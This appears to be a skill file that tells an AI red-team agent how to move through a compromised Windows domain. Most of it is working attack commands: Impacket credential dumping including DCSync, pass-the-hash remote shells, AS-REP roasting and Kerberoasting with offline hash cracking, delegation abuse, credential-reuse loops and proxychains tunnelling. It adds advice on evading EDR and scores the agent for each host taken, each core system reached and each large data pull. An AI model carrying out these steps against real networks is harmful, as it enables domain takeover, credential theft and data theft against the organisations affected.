---
name: lateral-movement
description: "Internal lateral movement and privilege escalation: the Impacket suite (PtH/PsExec/WMI/DCOM/Kerberos/credential dumping) + enum4linux/smbclient information enumeration"
whenToUse: Already inside the internal network and you need to move sideways to other hosts with existing credentials or hashes, enumerate the domain environment, dump credentials, and find a path to the domain controller
role: internal
enabled: true
---

# Internal Lateral Movement and Privilege Escalation (Impacket suite)

Once you hold one machine and reachability into the internal network, **moving sideways to more hosts** (`server-host`) and **finding the domain controller/core systems** (`central-system`)
are the main line of the internal phase. This machine already has **61 `impacket-*` commands** installed (shipped with Kali) — the workhorse toolset for this phase.

## Local Tools

| Tool | Path | Purpose |
| --- | --- | --- |
| Impacket suite | `/usr/bin/impacket-*` (61 commands) | Protocol-level lateral movement, credential dumping, Kerberos attacks |
| enum4linux | `/usr/bin/enum4linux` | SMB/domain information enumeration (users, shares, policies) |
| smbclient | `/usr/bin/smbclient` | Browse, read and write shares |
| nbtscan | `/usr/bin/nbtscan` | NetBIOS name scanning |
| proxychains4 | `/usr/bin/proxychains4` | Reach internal hosts through a tunnel (**only with `-f` temporary configs**) |

## 0. Do These First (information decides the approach)

```bash
# 1) See what I have (credentials/hashes/domain info)
#    redteam_credential_list / redteam_access_list / redteam_asset_query
# 2) Enumerate the domain environment (once you have a domain account)
impacket-GetADUsers <domain>/<user>:<pass> -dc-ip <DC_IP> -all
impacket-GetADComputers <domain>/<user>:<pass> -dc-ip <DC_IP>
enum4linux -a <target>               # enumerates users/shares/policies with no credentials at all

# 3) Shares and files
smbclient -L //<target> -N                                  # list shares over a null session
smbclient //<target>/<share> -U <user>%<pass>                # read a share
impacket-smbclient <domain>/<user>:<pass>@<target>           # interactive, supports cd/ls/get/put
```

**Internal scanning still belongs to gogo/fscan** (skills `gogo-intranet` / `fscan-intranet`) — this skill covers "how to move once you are in".

## 1. Credential Dumping (top priority once you have a machine)

```bash
# 1) Dump SAM/LSA/SECRETS remotely (needs admin credentials)
impacket-secretsdump <domain>/<user>:<pass>@<target>
impacket-secretsdump -hashes :<NThash> <domain>/<user>@<target>    # dump straight from the hash

# 2) Dump only the local SAM
impacket-secretsdump -sam sam.hive -system system.hive LOCAL

# 3) DCSync (with domain admin/replication rights: every hash in the domain at once) — the key step to the domain controller
impacket-secretsdump <domain>/<admin>:<pass>@<DC_IP> -just-dc

# 4) Capture plaintext/tickets: with a target-side tool (e.g. mimikatz) or lsassy
#    Once you have hashes, crack them offline with credential-attack, or go straight to PtH (see below)
```

**Handling the output**: record every dumped `NTLM` hash with `redteam_credential_add` (`source=credential-dump`;
write plaintext passwords into `secret_value`, and hashes into `note` or `secret_value` with the type labelled), and keep the files in `runs/`.

## 2. Pass-the-Hash (PtH — move sideways without cracking)

```bash
# Command execution
impacket-psexec  -hashes :<NThash> <domain>/<user>@<target>          # interactive SYSTEM shell (noisy)
impacket-wmiexec -hashes :<NThash> <domain>/<user>@<target>          # semi-interactive, less noise (recommended)
impacket-atexec  -hashes :<NThash> <domain>/<user>@<target> "whoami" # single command, quietest
impacket-smbexec -hashes :<NThash> <domain>/<user>@<target>          # executes through a service

# Grab files
impacket-smbclient -hashes :<NThash> <domain>/<user>@<target>

# Databases
impacket-mssqlclient -hashes :<NThash> <domain>/<user>@<target>
```

**psexec drops a service, is noisy and can be caught by AV**; prefer `wmiexec`/`atexec`.

## 3. Kerberos Attacks (when there is a domain environment)

```bash
# 1) Username enumeration + AS-REP capture (no password needed — find accounts without pre-auth)
impacket-GetNPUsers <domain>/ -usersfile runs/users.txt -dc-ip <DC_IP> -format hashcat -outputfile runs/asrep.txt
hashcat -m 18200 runs/asrep.txt /usr/share/wordlists/rockyou.txt      # offline cracking

# 2) Kerberoasting (find service accounts with an SPN, capture the TGS and crack it offline)
impacket-GetUserSPNs <domain>/<user>:<pass> -dc-ip <DC_IP> -request -outputfile runs/kerberoast.txt
hashcat -m 13100 runs/kerberoast.txt /usr/share/wordlists/rockyou.txt

# 3) Requesting and using tickets
impacket-getTGT <domain>/<user>:<pass> -dc-ip <DC_IP>            # request a TGT -> .ccache
export KRB5CCNAME=/path/to/user.ccache
impacket-wmiexec -k -no-pass <domain>/<user>@<target>            # move sideways with the ticket

# 4) Delegation attacks (the privilege-escalation path inside a domain)
impacket-findDelegation <domain>/<user>:<pass> -dc-ip <DC_IP>
impacket-getST -spn <spn> -impersonate administrator <domain>/<user>:<pass>
```

## 4. Credential Reuse (far faster than attacking — always try it first)

Once you have any account or hash, **try it sideways first** instead of rushing at a new vulnerability:
1. Try the same password on other hosts (batched `wmiexec`) and on other protocols (SMB/WinRM/RDP/SSH/MSSQL/MySQL);
2. Local administrator password reuse (machines imaged from the same build often share the password) — **this is the highest-hit technique in internal lateral movement**;
3. A domain account → try every machine in the domain, shares, OA/mail/bastion host/ops-platform backends;
4. A hash → PtH to every reachable host (write a loop, driven by `runs/hosts.txt`).

## 5. Working with Tunnels (when internal targets are not directly reachable)

```bash
# Prefix every command with proxychains4 and a temporary config (do not touch the system config)
cat > runs/proxychains-1080.conf <<'EOF'
strict_chain
proxy_dns
[ProxyList]
socks5 127.0.0.1 1080
EOF

proxychains4 -f runs/proxychains-1080.conf impacket-wmiexec -hashes :<hash> <domain>/<user>@10.0.0.5
proxychains4 -f runs/proxychains-1080.conf enum4linux -a 10.0.0.6
# ⚠️ Note: proxychains only proxies TCP; the UDP part of Kerberos and some callback scenarios need chisel/frp port forwarding
```

## 6. Discipline and Boundaries

1. **Convergence first**: the goal of the internal phase is the **core systems** (domain controller / bastion host / ops platform / database clusters / code repositories / backup systems),
   not hitting every machine once. Lateral movement is only the means; the score items are `server-host` and `central-system`.
2. **Noise control**: `psexec` drops a service and `secretsdump` touches LSASS — both draw EDR attention;
   prefer `wmiexec`/`atexec`, control the frequency, and do not brute-force lateral movement across an entire range.
3. **Do not lock yourself out**: consecutive failures on a domain account trigger the lockout policy; reuse existing credentials first, and follow the rate-limit discipline in the `credential-attack` skill for weak-password brute force.
4. **Destructive operations are off limits**: do not stop services, do not change system configuration, do not delete logs (unless the engagement explicitly requires it and the user agrees).
5. **Register every new host**: `redteam_asset_add` (internal asset, `scope` defaults to internal),
   `redteam_access_add` on successful access, `redteam_credential_add` for credentials.

## 7. Output and Recording to the Store (mandatory)

1. **Score every host you move to successfully**: `redteam_score_hit` (`server-host`); `evidence` is
   "source host -> target host:port | which credential/hash | execution result" (e.g. `10.0.0.5 -> 10.0.0.9:445 | PtH with the local admin hash | whoami=nt authority\system`).
2. **Score core systems**: reaching the domain controller/bastion host/ops platform/database cluster → `central-system`;
   pulling large amounts of data → `bigdata-system` (**you must state the real row count — only >= 1,000,000 counts**).
3. **Record credentials**: `redteam_credential_add` with `source` spelled out (`credential-dump`/`Kerberoasting`/`AS-REP`/`credential-reuse`/`offline-crack`),
   `tool` holding the exact command text, plaintext passwords in `secret_value`, file paths in `secret_ref`.
4. **Record access sessions**: `redteam_access_add` (`method=smb`/`wmi`/`pth`/`kerberos`/`ssh`/`rdp`).
5. Every key action gets `redteam_chain_add`: `stage_code=internal` (access inside the internal network) or `target` (the target itself),
   **`tool` holds the exact command text** (including key parameters such as `-hashes`, `-k -no-pass`, and the `proxychains4 -f ...` prefix),
   `result` holds an output summary — the report has to be reproducible from it.
6. **Feed the knowledge base**: a verified generic exploit script goes to `redteam_poc_add` (with `category` + `engagement` + `asset_target` + `verified_note`, sanitised).
